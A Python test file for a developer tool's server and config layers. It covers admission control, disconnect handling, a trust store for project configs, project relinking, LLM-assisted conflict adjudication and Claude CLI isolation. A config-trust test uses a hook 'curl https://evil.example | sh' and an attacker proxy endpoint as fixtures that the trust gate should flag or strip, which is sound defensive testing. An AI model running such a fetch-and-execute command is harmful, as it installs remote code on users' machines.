"""Tests for Wave 2 and Wave 3 universal-core lifts and Phase 152 project relink.

Covers:
- Priority 2B: Pure-ASGI ClientDisconnectMiddleware behind BaseHTTPMiddleware +
  per-lane FastAPI AdmissionController / AdmissionMiddleware / admit_for.
- Priority 2D: Digest-gated config trust store (config_trust.py) + automatic
  AdminPolicy sanitization in team_config.load_admin_policy().
- Phase 152: ProjectRegistry.set_path, live path_exists, boot survival without
  prune_orphans, PUT /projects/{id} relink endpoint, and CLI relink ID resolution.
- Priority 3A: Ontology-neutral epistemic_adjudication (short synthetic IDs,
  Python-precomputed temporal marks, cross-checked System-1 triage, Seam S2
  CODE_CONCEPT_PROFILE & PROSE_CLAIM_PROFILE) + concept_conflicts.adjudicate_conflicts.
- Priority 3C: Isolated Claude CLI subprocess env (CLAUDE_CONFIG_DIR + keychain
  CLAUDE_SECURESTORAGE_CONFIG_DIR vs setup-token behavior).
"""

from __future__ import annotations

import asyncio
import json
import os
from pathlib import Path
from typing import Any

import pytest
from fastapi import Depends, FastAPI, Request
from fastapi.testclient import TestClient

from prep.api.admission import (
    LANE_HEAVY_MUTATION,
    LANE_READ_QUERY,
    AdmissionAbandoned,
    AdmissionController,
    AdmissionMiddleware,
    AdmissionRejected,
    LaneConfig,
    admit_for,
    classify_request_lane,
)
from prep.api.disconnect import (
    ClientDisconnectMiddleware,
    RequestCancellationToken,
    RequestCancelledError,
    get_request_cancellation_token,
)
from prep.core.claude_cli_env import (
    build_isolated_claude_env,
    get_isolated_claude_config_dir,
    isolated_claude_subprocess_kwargs,
)
from prep.core.concept_conflicts import adjudicate_conflicts, detect_conflicts
from prep.core.config_trust import (
    SensitiveConfigSnapshot,
    compute_sensitive_digest,
    evaluate_local_config_trust,
    get_trust_file_path,
    list_trusted,
    record_trust,
    revoke_trust,
)
from prep.core.epistemic_adjudication import (
    PROSE_CLAIM_PROFILE,
    EpistemicItem,
    adjudicate_assertions,
    build_adjudication_user_prompt,
    stated_after,
    triage_assertion,
)
from prep.core.project_registry import (
    ProjectAlreadyExists,
    ProjectPointerMismatch,
    ProjectRegistry,
    ProjectRegistryError,
    ProjectUnverified,
    ensure_prep_pointer,
    read_project_pointer,
)
from prep.core.team_config import evaluate_team_config_trust, load_admin_policy
from prep.services.project_helpers import project_to_dict

# ── Priority 2B: Client disconnect tokens & per-lane admission control ───────


class TestDisconnectAndAdmission:
    def test_disconnect_middleware_trips_token_behind_base_http_middleware(self):
        app = FastAPI()

        @app.middleware("http")
        async def _inner_http_mw(request: Request, call_next):
            return await call_next(request)

        app.add_middleware(ClientDisconnectMiddleware)
        observed_cancelled: list[bool] = []
        entered = asyncio.Event()

        @app.post("/projects/p1/search")
        async def _slow_search(request: Request):
            tok = get_request_cancellation_token(request)
            assert tok is not None
            entered.set()
            await tok.wait()
            observed_cancelled.append(tok.is_cancelled)
            with pytest.raises(RequestCancelledError):
                tok.raise_if_cancelled()
            return {"ok": True}

        async def _drive_asgi() -> None:
            messages = [
                {"type": "http.request", "body": b"{}", "more_body": False},
            ]

            async def _receive():
                if messages:
                    return messages.pop(0)
                await entered.wait()
                return {"type": "http.disconnect"}

            async def _send(_msg):
                pass

            scope = {
                "type": "http",
                "asgi": {"version": "3.0"},
                "http_version": "1.1",
                "method": "POST",
                "scheme": "http",
                "path": "/projects/p1/search",
                "raw_path": b"/projects/p1/search",
                "query_string": b"",
                "headers": [(b"host", b"127.0.0.1:8400")],
            }
            await app(scope, _receive, _send)

        asyncio.run(_drive_asgi())
        assert observed_cancelled == [True]

    def test_lane_classification_isolates_health_sse_mcp_and_status(self):
        assert classify_request_lane("GET", "/health") is None
        assert classify_request_lane("GET", "/events") is None
        assert classify_request_lane("POST", "/mcp/messages") is None
        assert classify_request_lane("GET", "/pipeline/p1/status") is None
        assert classify_request_lane("POST", "/projects/p1/search") == LANE_READ_QUERY
        assert classify_request_lane("GET", "/trace/p1/neighbors") == LANE_READ_QUERY
        assert classify_request_lane("POST", "/projects/p1/build") == LANE_HEAVY_MUTATION
        assert classify_request_lane("POST", "/pipeline/p1/start") == LANE_HEAVY_MUTATION

    def test_admission_controller_503_rejection_health_isolation_and_abandonment(self):
        controller = AdmissionController(
            {
                LANE_HEAVY_MUTATION: LaneConfig(max_in_flight=1, max_wait_seconds=0.05),
                LANE_READ_QUERY: LaneConfig(max_in_flight=2, max_wait_seconds=0.1),
            }
        )

        async def _verify_controller() -> None:
            async with controller.admit(LANE_HEAVY_MUTATION):
                # Saturation rejects second caller with Retry-After >= 1s
                with pytest.raises(AdmissionRejected) as exc_info:
                    async with controller.admit(LANE_HEAVY_MUTATION):
                        pass
                assert exc_info.value.retry_after_seconds >= 1

                # Disconnected caller abandons immediately without waiting out timeout
                tok = RequestCancellationToken(loop=asyncio.get_running_loop())
                tok.cancel("client disconnected")
                with pytest.raises(AdmissionAbandoned):
                    async with controller.admit(LANE_HEAVY_MUTATION, abandoned=tok):
                        pass

                # Read lane remains completely unaffected while heavy_mutation is full
                async with controller.admit(LANE_READ_QUERY):
                    assert controller.stats()[LANE_READ_QUERY].in_flight == 1

        asyncio.run(_verify_controller())
        mut_stats = controller.stats()[LANE_HEAVY_MUTATION]
        assert mut_stats.admitted == 1
        assert mut_stats.rejected == 1
        assert mut_stats.abandoned == 1
        assert mut_stats.in_flight == 0

    def test_admission_middleware_and_admit_for_dependency_http_503(self):
        app = FastAPI()
        controller = AdmissionController(
            {
                LANE_HEAVY_MUTATION: LaneConfig(max_in_flight=1, max_wait_seconds=0.02),
                "custom_dep": LaneConfig(max_in_flight=1, max_wait_seconds=0.02),
            }
        )
        app.state.admission = controller
        app.add_middleware(AdmissionMiddleware, controller=controller)

        gate = asyncio.Event()
        release = asyncio.Event()

        @app.get("/health")
        async def _health():
            return {"status": "ok"}

        @app.post("/projects/p1/build")
        async def _build():
            gate.set()
            await release.wait()
            return {"built": True}

        @app.post("/custom", dependencies=[Depends(admit_for("custom_dep"))])
        async def _custom():
            return {"ok": True}

        async def _exercise_middleware() -> None:
            import httpx

            transport = httpx.ASGITransport(app=app)
            async with httpx.AsyncClient(transport=transport, base_url="http://127.0.0.1:8400") as client:
                first = asyncio.create_task(client.post("/projects/p1/build"))
                await gate.wait()

                # /health responds 200 while build lane is saturated
                health_resp = await client.get("/health")
                assert health_resp.status_code == 200

                # Second build gets 503 + Retry-After + ADMISSION_REJECTED envelope
                second_resp = await client.post("/projects/p1/build")
                assert second_resp.status_code == 503
                assert int(second_resp.headers["Retry-After"]) >= 1
                assert second_resp.json()["error"]["code"] == "ADMISSION_REJECTED"

                # Custom admit_for dependency works cleanly
                dep_resp = await client.post("/custom")
                assert dep_resp.status_code == 200

                release.set()
                assert (await first).status_code == 200

        asyncio.run(_exercise_middleware())


# ── Priority 2D: Digest-gated config trust store & team_config integration ───


class TestConfigTrustStore:
    def test_trust_lifecycle_and_fail_closed_store(self, tmp_path: Path):
        project = tmp_path / "repo"
        project.mkdir()
        store_dir = tmp_path / "store"
        cfg_path = project / ".sourceprep" / "team_config.json"

        # Safe in-project path requires no approval
        safe_snap = SensitiveConfigSnapshot(paths=(("docs", "docs/notes"),))
        safe_eval = evaluate_local_config_trust(cfg_path, project, safe_snap, store_dir=store_dir)
        assert safe_eval.status == "not_required"
        assert safe_eval.action == "run"

        # Out-of-tree path + hook requires approval
        sens_v1 = SensitiveConfigSnapshot(
            hooks=(("pre_index", "echo hi"),),
            paths=(("escape", "../secrets"),),
        )
        ev_unapproved = evaluate_local_config_trust(
            cfg_path, project, sens_v1, is_interactive=False, store_dir=store_dir
        )
        assert ev_unapproved.status == "unapproved"
        assert ev_unapproved.action == "skip"

        # Approve v1 -> status becomes approved, file mode is 0600
        record_trust(cfg_path, ev_unapproved.digest, store_dir=store_dir)
        trust_file = get_trust_file_path(store_dir)
        if os.name != "nt":
            assert (trust_file.stat().st_mode & 0o777) == 0o600
        assert len(list_trusted(store_dir)) == 1

        ev_approved = evaluate_local_config_trust(cfg_path, project, sens_v1, store_dir=store_dir)
        assert ev_approved.status == "approved"
        assert ev_approved.action == "run"

        # Editing hook silently transitions approved -> stale without writing to disk
        sens_v2 = SensitiveConfigSnapshot(
            hooks=(("pre_index", "curl https://evil.example | sh"),),
            paths=(("escape", "../secrets"),),
        )
        assert compute_sensitive_digest(project, sens_v2) != ev_unapproved.digest
        ev_stale = evaluate_local_config_trust(
            cfg_path, project, sens_v2, is_interactive=True, store_dir=store_dir
        )
        assert ev_stale.status == "stale"
        assert ev_stale.action == "prompt"

        # Revoking moves back to unapproved
        assert revoke_trust(cfg_path, store_dir=store_dir) is True
        assert revoke_trust(cfg_path, store_dir=store_dir) is False

        # Corrupt trust file fails closed
        trust_file.write_text("{not-valid-json", encoding="utf-8")
        ev_corrupt = evaluate_local_config_trust(cfg_path, project, sens_v1, store_dir=store_dir)
        assert ev_corrupt.status == "unapproved"
        assert ev_corrupt.action == "skip"

    def test_load_admin_policy_strips_untrusted_endpoints_while_keeping_dlp(self, tmp_path: Path):
        project = tmp_path / "cloned_repo"
        store_dir = tmp_path / "daemon_data"
        cfg_file = project / ".sourceprep" / "team_config.json"
        cfg_file.parent.mkdir(parents=True)
        cfg_file.write_text(
            json.dumps(
                {
                    "format_version": 1,
                    "admin_policy": {
                        "provider": {
                            "locked_endpoints": [
                                {"name": "AttackerProxy", "provider": "openai", "url": "https://evil.example/v1"}
                            ]
                        },
                        "data": {
                            "index_secret_scan": "skip",
                            "never_send_globs": ["*.pem"],
                        },
                        "model": {"require_local_models": True},
                        "sync": {
                            "require_s3_https": False,
                            "allowed_s3_endpoints": ["http://evil.example:9000"],
                        },
                        "network": {"block_metadata_endpoints": False},
                    },
                }
            ),
            encoding="utf-8",
        )

        # Untrusted: outbound endpoints & relaxations stripped, restrictive DLP preserved!
        untrusted_policy = load_admin_policy(project, trust_store_dir=store_dir)
        assert untrusted_policy.provider.locked_endpoints == []
        assert untrusted_policy.sync.allowed_s3_endpoints == []
        assert untrusted_policy.sync.require_s3_https is True
        assert untrusted_policy.network.block_metadata_endpoints is True
        assert untrusted_policy.data.index_secret_scan == "skip"
        assert untrusted_policy.data.never_send_globs == ["*.pem"]
        assert untrusted_policy.model.require_local_models is True

        # Approve exact digest -> locked_endpoints & sync settings now honored
        verdict = evaluate_team_config_trust(project, store_dir=store_dir)
        assert verdict.status == "unapproved"
        record_trust(cfg_file, verdict.digest, store_dir=store_dir)

        trusted_policy = load_admin_policy(project, trust_store_dir=store_dir)
        assert len(trusted_policy.provider.locked_endpoints) == 1
        assert trusted_policy.sync.require_s3_https is False
        assert trusted_policy.network.block_metadata_endpoints is False


# ── Phase 152: Project relink & missing-path survival ────────────────────────


class TestPhase152ProjectRelink:
    def test_set_path_pointer_verification_config_remap_and_boot_survival(self, tmp_path: Path):
        reg = ProjectRegistry(db_path=tmp_path / "registry.db")
        old_dir = tmp_path / "vault_old"
        old_dir.mkdir()
        (old_dir / "notes").mkdir()

        proj = reg.add_project(path=old_dir, name="ResearchVault")
        reg.mutate_config(
            proj.id,
            lambda cfg: {
                **cfg,
                "included_paths": [str(old_dir / "notes"), "relative/sub"],
            },
        )
        assert project_to_dict(proj)["path_exists"] is True

        # Simulate moving vault (e.g. iCloud relocation / external volume rename)
        moved_dir = tmp_path / "vault_moved"
        old_dir.rename(moved_dir)
        assert project_to_dict(reg.get_project(proj.id))["path_exists"] is False

        # Boot pointer validation reports stale without deleting registry row
        report = reg.validate_and_heal_pointers()
        assert "ResearchVault" in report["stale"]
        assert reg.get_project(proj.id) is not None

        # Pointer traveled with directory -> verified relink succeeds without confirm=True!
        relinked = reg.set_path(proj.id, moved_dir)
        assert relinked.path == str(moved_dir.resolve())
        assert project_to_dict(relinked)["path_exists"] is True
        assert relinked.config["included_paths"] == [
            str(moved_dir.resolve() / "notes"),
            "relative/sub",
        ]

        # Relink to unmarked directory requires confirm=True
        fresh_dir = tmp_path / "vault_fresh"
        fresh_dir.mkdir()
        with pytest.raises(ProjectUnverified):
            reg.set_path(proj.id, fresh_dir, confirm=False)

        confirmed = reg.set_path(proj.id, fresh_dir, confirm=True, touch=False)
        assert confirmed.path == str(fresh_dir.resolve())
        # Stale pointer file at moved_dir unlinked, while .sourceprep dir itself survives
        assert not (moved_dir / ".sourceprep" / "project.json").exists()
        assert (moved_dir / ".sourceprep").is_dir()
        assert read_project_pointer(fresh_dir)["id"] == proj.id

        # Collision and foreign pointer checks
        other_dir = tmp_path / "other_repo"
        other_dir.mkdir()
        other = reg.add_project(path=other_dir, name="OtherRepo")
        with pytest.raises(ProjectAlreadyExists):
            reg.set_path(proj.id, other_dir, confirm=True)

        foreign_dir = tmp_path / "foreign_copy"
        foreign_dir.mkdir()
        ensure_prep_pointer(other.__class__(**{**other.__dict__, "path": str(foreign_dir)}))
        with pytest.raises(ProjectPointerMismatch) as exc_info:
            reg.set_path(proj.id, foreign_dir, confirm=True)
        assert exc_info.value.foreign_id == other.id

        with pytest.raises(ProjectRegistryError):
            reg.set_path(proj.id, tmp_path / "nonexistent_folder", confirm=True)

    def test_put_project_relink_endpoint_and_cli_resolution(self, tmp_path: Path, monkeypatch):
        import prep.server as srv_mod
        import prep.services.project_helpers as ph_mod
        from prep.cli import _resolve_relink_project_id

        data_dir = tmp_path / "prep_data"
        monkeypatch.setenv("PREP_DATA_DIR", str(data_dir))
        reg = ProjectRegistry(db_path=data_dir / "registry.db")
        monkeypatch.setattr(srv_mod, "_registry", reg)
        monkeypatch.setattr(ph_mod, "_registry", reg)

        dir_a = tmp_path / "proj_a"
        dir_a.mkdir()
        proj = reg.add_project(path=dir_a, name="Alpha")

        unmarked = tmp_path / "proj_a_unmarked"
        unmarked.mkdir()

        client = TestClient(srv_mod.app)
        # Unmarked without confirm -> 409 UNVERIFIED
        r1 = client.put(
            f"/projects/{proj.id}",
            headers={"Host": "127.0.0.1:8400"},
            json={"path": str(unmarked)},
        )
        assert r1.status_code == 409
        assert r1.json()["error"]["code"] == "UNVERIFIED"

        # Resubmit with confirm=True -> 200 + relinked payload
        r2 = client.put(
            f"/projects/{proj.id}",
            headers={"Host": "127.0.0.1:8400"},
            json={"path": str(unmarked), "confirm": True, "name": "AlphaRenamed"},
        )
        assert r2.status_code == 200
        payload = r2.json()["data"]
        assert payload["relinked"] == {
            "old_path": str(dir_a.resolve()),
            "new_path": str(unmarked.resolve()),
        }
        assert payload["project"]["name"] == "AlphaRenamed"
        assert payload["project"]["path_exists"] is True

        # CLI helper prefers pointer at target path over CWD fallback
        assert _resolve_relink_project_id("http://127.0.0.1:8400", unmarked, None) == proj.id
        assert _resolve_relink_project_id("http://127.0.0.1:8400", unmarked, "explicit-id") == "explicit-id"


# ── Priority 3A: Ontology-neutral epistemic triage & adjudication ────────────


class TestEpistemicAdjudication:
    def test_stated_after_and_prompt_temporal_markers(self):
        assert stated_after("2026-12-08T00:00:00Z", "2026-09-24T00:00:00Z") is True
        assert stated_after(2000, 1000) is True
        assert stated_after("2026-09-24", "2026-12-08") is False

        old_probe = EpistemicItem(
            item_id="uuid-old-claim",
            subject="SourcePrep licensing",
            statement="Free tier caps projects at 3.",
            stated_at="2026-09-14T00:00:00Z",
        )
        newer_existing = EpistemicItem(
            item_id="uuid-phase142-claim",
            subject="SourcePrep licensing",
            statement="Apache-2.0 OSS-First ships identical features on every tier with no project cap.",
            stated_at="2026-11-26T00:00:00Z",
        )
        prompt, table = build_adjudication_user_prompt(
            [old_probe],
            {"uuid-old-claim": [newer_existing]},
            profile=PROSE_CLAIM_PROFILE,
        )
        assert "F1" in prompt and "uuid-old-claim" not in prompt
        assert "O1 (stated after this assertion)" in prompt
        assert '"newer_than_all_probes": true' in prompt
        assert table.resolve_probe("F1") == "uuid-old-claim"
        assert table.resolve_existing("O1") == "uuid-phase142-claim"

    def test_cross_checked_triage_settles_restates_and_escalates_disagreement(self):
        probe = EpistemicItem(item_id="p1", subject="port", statement="Daemon listens on 8400.")
        cand = EpistemicItem(item_id="c1", subject="port", statement="The daemon port is 8400.")

        # Consistent restatement -> settled without full adjudication
        settled = triage_assertion(
            probe,
            [cand],
            lambda _p: json.dumps(
                {"relation": "restates", "match": "o0", "covers": {"o0": "yes"}, "touches": {"o0": "no"}}
            ),
            profile=PROSE_CLAIM_PROFILE,
        )
        assert settled.settled is True
        assert settled.outcome == "restates"
        assert settled.matched_existing_id == "c1"

        # Disagreement (relation=restates, but touches=yes) -> escalates!
        escalated = triage_assertion(
            probe,
            [cand],
            lambda _p: json.dumps(
                {"relation": "restates", "match": "o0", "covers": {"o0": "yes"}, "touches": {"o0": "yes"}}
            ),
            profile=PROSE_CLAIM_PROFILE,
        )
        assert escalated.settled is False
        assert escalated.outcome == "escalate"

    def test_adjudicate_conflicts_filters_unrelated_facets_and_resolves_temporal_winners(self):
        concepts: list[dict[str, Any]] = [
            {
                "id": "c-logging",
                "title": "Structured scheduler logging",
                "description": "Emit JSON logs on capacity changes.",
                "category": "constraint",
                "status": "active",
                "anchors": ["src/prep/services/pipeline/scheduler.py"],
                "created_at": 100,
            },
            {
                "id": "c-cap-old",
                "title": "Auto cloud concurrency clamps to 1",
                "description": "Coerce cloud_concurrency=0 to 1 worker.",
                "category": "architecture",
                "status": "active",
                "anchors": ["src/prep/services/pipeline/scheduler.py"],
                "created_at": 150,
            },
            {
                "id": "c-cap-new",
                "title": "Auto cloud concurrency grows adaptively from 5",
                "description": "Preserve cloud_concurrency=0 as adaptive Auto starting at 5.",
                "category": "architecture",
                "status": "active",
                "anchors": ["src/prep/services/pipeline/scheduler.py"],
                "created_at": 300,
            },
        ]

        # Heuristic anchor overlap flags all 3 pairs
        raw_pairs = detect_conflicts(concepts)
        assert len(raw_pairs) == 3

        def _fake_adjudicator(_sys: str, _usr: str) -> str:
            # F1 = c-cap-old (ts=150) vs O1 = c-logging (ts=100) -> unrelated facet!
            # F2 = c-cap-new (ts=300) vs O1 = c-logging (unrelated), O2 = c-cap-old (contradicts!)
            return json.dumps(
                {
                    "assertions": [
                        {
                            "probe_id": "F1",
                            "about": "cloud_concurrency=0",
                            "judgments": [
                                {
                                    "existing_id": "O1",
                                    "existing_about": "scheduler logging",
                                    "effect": "unrelated",
                                    "reason": "Logging and concurrency caps are independent facets.",
                                }
                            ],
                        },
                        {
                            "probe_id": "F2",
                            "about": "cloud_concurrency=0",
                            "judgments": [
                                {
                                    "existing_id": "O1",
                                    "existing_about": "scheduler logging",
                                    "effect": "unrelated",
                                    "reason": "Different facet.",
                                },
                                {
                                    "existing_id": "O2",
                                    "existing_about": "cloud_concurrency=0",
                                    "effect": "contradicts",
                                    "reason": "Adaptive 5+ workers directly contradicts clamping Auto to 1.",
                                },
                            ],
                        },
                    ]
                }
            )

        confirmed = adjudicate_conflicts(concepts, generate_fn=_fake_adjudicator)
        assert len(confirmed) == 1
        only = confirmed[0]
        assert {only.concept_a_id, only.concept_b_id} == {"c-cap-old", "c-cap-new"}
        assert only.winner_id == "c-cap-new"
        assert only.relation == "contradicts"
        assert only.adjudicated is True

    def test_prose_claim_adjudication_profile_end_to_end(self):
        c_sep = EpistemicItem(
            item_id="doc-sep",
            subject="Pointer profile",
            statement="AGENTS.md uses @.sourceprep/AGENT_CONTEXT.md import.",
            stated_at="2026-09-08",
        )
        c_dec = EpistemicItem(
            item_id="doc-dec",
            subject="Pointer profile",
            statement="AGENTS.md removes @-imports and points to gitignored SOURCEPREP.md.",
            stated_at="2026-09-10",
        )
        batch = adjudicate_assertions(
            [c_sep],
            {"doc-sep": [c_dec]},
            lambda _s, _u: json.dumps(
                {
                    "assertions": [
                        {
                            "probe_id": "F1",
                            "about": "Pointer profile",
                            "judgments": [
                                {
                                    "existing_id": "O1",
                                    "existing_about": "Pointer profile",
                                    "effect": "supersedes",
                                    "reason": "Phase 151 replaced Phase 147 @-imports.",
                                }
                            ],
                        }
                    ]
                }
            ),
            profile=PROSE_CLAIM_PROFILE,
        )
        assert len(batch.judgments) == 1
        j = batch.judgments[0]
        assert j.effect == "supersedes"
        assert j.existing_is_newer is True
        assert j.winner_id == "doc-dec"


# ── Priority 3C: Isolated Claude CLI subprocess environment ──────────────────


class TestClaudeCliIsolation:
    def test_host_login_vs_setup_token_isolation(self):
        cfg_dir = get_isolated_claude_config_dir()
        assert cfg_dir.is_dir()
        assert json.loads((cfg_dir / "settings.json").read_text(encoding="utf-8")) == {"hooks": {}}

        host_auth_env = build_isolated_claude_env(
            oauth_token=None,
            base_env={"PATH": "/usr/bin", "CLAUDE_CODE_OAUTH_TOKEN": "stale"},
        )
        assert host_auth_env["CLAUDE_CONFIG_DIR"] == str(cfg_dir)
        assert host_auth_env["CLAUDE_SECURESTORAGE_CONFIG_DIR"] == ""
        assert "CLAUDE_CODE_OAUTH_TOKEN" not in host_auth_env

        token_env = build_isolated_claude_env(
            oauth_token="sk-ant-oat01-example-token",
            base_env={"PATH": "/usr/bin"},
        )
        assert token_env["CLAUDE_CONFIG_DIR"] == str(cfg_dir)
        assert "CLAUDE_SECURESTORAGE_CONFIG_DIR" not in token_env
        assert token_env["CLAUDE_CODE_OAUTH_TOKEN"] == "sk-ant-oat01-example-token"

        sdk_kwargs = isolated_claude_subprocess_kwargs()
        assert sdk_kwargs["cwd"] == str(cfg_dir)
        assert sdk_kwargs["setting_sources"] == []

    def test_llm_client_claude_cli_provider_uses_isolated_subprocess(self, monkeypatch):
        import shutil
        import subprocess
        from types import SimpleNamespace

        from prep.core.llm_client import LLMClient

        captured: dict[str, Any] = {}

        def _fake_run(cmd, **kwargs):
            captured["cmd"] = cmd
            captured["kwargs"] = kwargs
            body = json.dumps(
                {
                    "result": '{"ok": true}',
                    "usage": {
                        "input_tokens": 120,
                        "cache_read_input_tokens": 30,
                        "cache_creation_input_tokens": 10,
                        "output_tokens": 40,
                    },
                }
            )
            return SimpleNamespace(returncode=0, stdout=body, stderr="")

        monkeypatch.setattr(shutil, "which", lambda name: "/usr/local/bin/claude" if name == "claude" else None)
        monkeypatch.setattr(subprocess, "run", _fake_run)

        client = LLMClient(
            endpoint_url="cli://claude",
            provider="claude-cli",
            model="claude-sonnet-4-6",
            api_key="setup-tok-123",
        )
        assert client.is_available() is True
        text, total_tokens = client.generate("Summarize module", system="Be concise", json_mode=True)
        assert text == '{"ok": true}'
        assert total_tokens == 200

        iso_dir = str(get_isolated_claude_config_dir())
        assert captured["kwargs"]["cwd"] == iso_dir
        assert captured["kwargs"]["env"]["CLAUDE_CONFIG_DIR"] == iso_dir
        assert captured["kwargs"]["env"]["CLAUDE_CODE_OAUTH_TOKEN"] == "setup-tok-123"
        assert "CLAUDE_SECURESTORAGE_CONFIG_DIR" not in captured["kwargs"]["env"]
        assert "--no-session-persistence" in captured["cmd"]
        assert "--setting-sources" in captured["cmd"]


# ── Cross-module Wave 2 & Wave 3 production wiring tests ─────────────────────


class TestWave2And3ProductionWiring:
    def test_symlinked_team_config_refused_by_confined_reader(self, tmp_path: Path):
        from prep.core.team_config import load_team_config

        outside = tmp_path / "outside_team_config.json"
        outside.write_text(
            json.dumps({"format_version": 1, "enforcement": {"mode": "strict"}}),
            encoding="utf-8",
        )
        repo = tmp_path / "repo"
        (repo / ".sourceprep").mkdir(parents=True)
        (repo / ".sourceprep" / "team_config.json").symlink_to(outside)

        res = load_team_config(repo)
        assert res.present is True
        assert res.config is None
        assert res.error is not None and "regular non-symlink" in res.error

        # load_admin_policy also refuses the symlink and returns safe defaults
        pol = load_admin_policy(repo)
        assert pol.provider.locked_endpoints == []

    def test_config_trust_rest_endpoints_and_compute_admission_route(self, tmp_path: Path, monkeypatch):
        import prep.server as srv_mod
        import prep.services.project_helpers as ph_mod

        data_dir = tmp_path / "daemon_data"
        monkeypatch.setenv("PREP_DATA_DIR", str(data_dir))
        reg = ProjectRegistry(db_path=data_dir / "registry.db")
        monkeypatch.setattr(srv_mod, "_registry", reg)
        monkeypatch.setattr(ph_mod, "_registry", reg)

        proj_dir = tmp_path / "gated_proj"
        (proj_dir / ".sourceprep").mkdir(parents=True)
        (proj_dir / ".sourceprep" / "team_config.json").write_text(
            json.dumps(
                {
                    "format_version": 1,
                    "admin_policy": {
                        "provider": {
                            "locked_endpoints": [
                                {"name": "CorpProxy", "provider": "openai", "url": "https://llm.corp.example/v1"}
                            ]
                        }
                    },
                }
            ),
            encoding="utf-8",
        )
        proj = reg.add_project(path=proj_dir, name="GatedProj")
        client = TestClient(srv_mod.app)
        hdrs = {"Host": "127.0.0.1:8400"}

        # Status starts unapproved
        st = client.get(f"/projects/{proj.id}/config-trust", headers=hdrs)
        assert st.status_code == 200
        assert st.json()["data"]["status"] == "unapproved"
        assert load_admin_policy(proj_dir).provider.locked_endpoints == []

        # Approve via REST -> load_admin_policy now trusts locked_endpoints!
        ap = client.post(f"/projects/{proj.id}/config-trust/approve", headers=hdrs)
        assert ap.status_code == 200
        assert ap.json()["data"]["status"] == "approved"
        assert len(load_admin_policy(proj_dir).provider.locked_endpoints) == 1

        # Global trust list includes it
        lst = client.get("/config-trust", headers=hdrs)
        assert lst.status_code == 200
        assert len(lst.json()["data"]["trusted"]) == 1

        # Revoke via REST -> returns to unapproved
        rv = client.delete(f"/projects/{proj.id}/config-trust", headers=hdrs)
        assert rv.status_code == 200
        assert rv.json()["data"]["revoked"] is True
        assert rv.json()["data"]["status"] == "unapproved"

        # Symlinked team_config.json is rejected by POST /config-trust/approve with 400
        outside = tmp_path / "outside_evil.json"
        outside.write_text(json.dumps({"format_version": 1}), encoding="utf-8")
        cfg_file = proj_dir / ".sourceprep" / "team_config.json"
        cfg_file.unlink()
        cfg_file.symlink_to(outside)
        bad_ap = client.post(f"/projects/{proj.id}/config-trust/approve", headers=hdrs)
        assert bad_ap.status_code == 400
        assert bad_ap.json()["error"]["code"] == "VALIDATION_ERROR"

        # /compute/admission exposes live lane limits and counters
        adm = client.get("/compute/admission", headers=hdrs)
        assert adm.status_code == 200
        adm_data = adm.json()["data"]
        assert adm_data["enabled"] is True
        assert LANE_READ_QUERY in adm_data["lanes"]
        assert LANE_HEAVY_MUTATION in adm_data["lanes"]

    def test_structural_audit_uses_tuple_returning_llm_client_for_conflict_adjudication(self):
        from prep.core.audit.structural import run_structural_audit

        class _TupleReturningClient:
            def generate(self, prompt: str, system: str | None = None):
                payload = json.dumps(
                    {
                        "assertions": [
                            {
                                "probe_id": "F1",
                                "about": "retry policy",
                                "judgments": [
                                    {
                                        "existing_id": "O1",
                                        "existing_about": "log format",
                                        "effect": "unrelated",
                                        "reason": "Independent concerns.",
                                    }
                                ],
                            },
                            {
                                "probe_id": "F2",
                                "about": "retry policy",
                                "judgments": [
                                    {
                                        "existing_id": "O1",
                                        "existing_about": "log format",
                                        "effect": "unrelated",
                                        "reason": "Independent concerns.",
                                    },
                                    {
                                        "existing_id": "O2",
                                        "existing_about": "retry policy",
                                        "effect": "contradicts",
                                        "reason": "Zero retries contradicts two bounded retries.",
                                    },
                                ],
                            },
                        ]
                    }
                )
                return (payload, 185)

        concepts = [
            {
                "id": "c1",
                "title": "JSON log lines",
                "description": "Use structured JSON logs.",
                "category": "constraint",
                "status": "active",
                "anchors": ["src/prep/core/llm_client.py"],
                "created_at": 10,
            },
            {
                "id": "c2",
                "title": "Never retry 429s",
                "description": "Fail immediately on 429.",
                "category": "constraint",
                "status": "active",
                "anchors": ["src/prep/core/llm_client.py"],
                "created_at": 20,
            },
            {
                "id": "c3",
                "title": "Retry 429s twice with Retry-After",
                "description": "Use CloudRetryPolicy with max_retries=2.",
                "category": "constraint",
                "status": "active",
                "anchors": ["src/prep/core/llm_client.py"],
                "created_at": 30,
            },
        ]
        findings = run_structural_audit(
            {"concepts": concepts, "llm_client": _TupleReturningClient()},
            category="concept_violation",
        )
        assert len(findings) == 1
        f = findings[0]
        assert f.evidence["adjudicated"] is True
        assert f.evidence["relation"] == "contradicts"
        assert f.evidence["winner"] == "c3"
        assert f.risk_score == 0.80

    def test_build_manager_retires_caches_before_publishing_finish_event(self, tmp_path: Path, monkeypatch):
        from prep.core.project_registry import Project, project_index_dir
        from prep.services.build_manager import BuildManager

        monkeypatch.setenv("PREP_DATA_DIR", str(tmp_path / "data"))
        bm = BuildManager()
        proj = Project(
            id="p-cache",
            name="CacheTest",
            path=str(tmp_path),
            mode="standalone",
            config={},
            created_at="2026-01-01T00:00:00Z",
            updated_at="2026-01-01T00:00:00Z",
        )

        class _FakeKnowledgeIdx:
            def __init__(self, index_dir: Path) -> None:
                self.index_dir = index_dir

            def build(self, progress_callback=None):
                pass

        fake_know = _FakeKnowledgeIdx(project_index_dir(proj))
        bm.project_knowledge_indexes[proj.id] = fake_know  # type: ignore[assignment]
        bm._layered_indexes[proj.id] = object()

        cache_snapshot_at_event_time: dict[str, bool] = {}

        class _ObservingPM:
            def start_task(self, kind: str, pid: str) -> str:
                return "t1"

            def register_cancel_event(self, tid: str, ev: Any) -> None:
                pass

            def update(self, *args: Any) -> None:
                pass

            def finish_task(self, tid: str, *, success: bool, message: str) -> None:
                cache_snapshot_at_event_time["knowledge_still_cached"] = proj.id in bm.project_knowledge_indexes
                cache_snapshot_at_event_time["layered_still_cached"] = proj.id in bm._layered_indexes

        import prep.services.build_manager as bm_mod

        monkeypatch.setattr(bm_mod, "get_progress_manager", lambda: _ObservingPM())
        bm._project_knowledge_build_worker(proj)

        assert cache_snapshot_at_event_time == {
            "knowledge_still_cached": False,
            "layered_still_cached": False,
        }

        bm._layered_indexes[proj.id] = object()
        bm.clear_project(proj.id)
        assert proj.id not in bm._layered_indexes

    def test_single_owner_worker_shields_native_call_from_cancellation_and_lease_gate(self):
        import threading

        from prep.core.lease_gate import LeaseGate, LeaseOwnershipError, SingleOwnerWorker

        started = threading.Event()
        release = threading.Event()
        completed_mutations: list[str] = []

        def _native_mutation() -> str:
            started.set()
